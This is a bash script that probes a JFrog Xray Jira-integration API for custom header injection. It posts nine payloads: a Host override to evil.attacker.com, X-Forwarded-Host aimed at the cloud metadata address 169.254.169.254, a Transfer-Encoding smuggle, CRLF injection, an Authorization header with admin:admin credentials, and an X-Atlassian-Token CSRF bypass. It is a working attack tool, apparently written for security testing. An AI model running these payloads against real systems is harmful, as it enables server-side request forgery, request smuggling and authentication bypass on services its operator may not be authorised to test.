#!/bin/bash
#
# Header injection probe — tests custom header manipulation against
# the Xray Jira integration endpoint.
#
set -euo pipefail

: "${JF_URL:?Set JF_URL}"
: "${JF_USER:?Set JF_USER}"
: "${JF_PASSWORD:?Set JF_PASSWORD}"
: "${JIRA_URL:?Set JIRA_URL}"

echo "====================================="
echo " Custom Header Injection Testing"
echo " Target: ${JF_URL}"
echo "====================================="
echo ""

test_header() {
    local label=$1
    local extra_json=$2

    echo "──────────────────────────────────────"
    echo "[>] ${label}"
    echo ""

    response=$(curl -s -w "\n---HTTP_CODE:%{http_code}---" \
        -u "${JF_USER}:${JF_PASSWORD}" \
        -X POST "${JF_URL}/api/v1/ticketing/jira-integrations" \
        -H "Content-Type: application/json" \
        -d '{
            "connection_name": "header-test-'"$(date +%s)"'",
            "auth_type": "basic",
            "username": "test@test.com",
            "password": "test",
            "installation_type": "cloud",
            "jira_server_url": "'"${JIRA_URL}"'",
            "skip_proxy": false,
            '"${extra_json}"'
        }' 2>/dev/null)

    echo "$response"
    echo ""
}

test_header "Host header override" \
    '"custom_headers": {"Host": "evil.attacker.com"}'

test_header "X-Forwarded-For injection" \
    '"custom_headers": {"X-Forwarded-For": "127.0.0.1"}'

test_header "X-Forwarded-Host injection" \
    '"custom_headers": {"X-Forwarded-Host": "169.254.169.254"}'

test_header "Transfer-Encoding smuggle" \
    '"custom_headers": {"Transfer-Encoding": "chunked"}'

test_header "Connection header override" \
    '"custom_headers": {"Connection": "keep-alive, Transfer-Encoding"}'

test_header "CRLF in header value" \
    '"custom_headers": {"X-Custom": "value\r\nX-Injected: true"}'

test_header "Authorization override" \
    '"custom_headers": {"Authorization": "Basic YWRtaW46YWRtaW4="}'

test_header "Content-Type override" \
    '"custom_headers": {"Content-Type": "text/xml"}'

test_header "X-Atlassian-Token bypass" \
    '"custom_headers": {"X-Atlassian-Token": "no-check"}'

echo "====================================="
echo " Header injection testing complete."
echo " Review for:"
echo "   - Accepted headers that should be blocked"
echo "   - Different response codes per header"
echo "   - Response body differences"
echo "====================================="
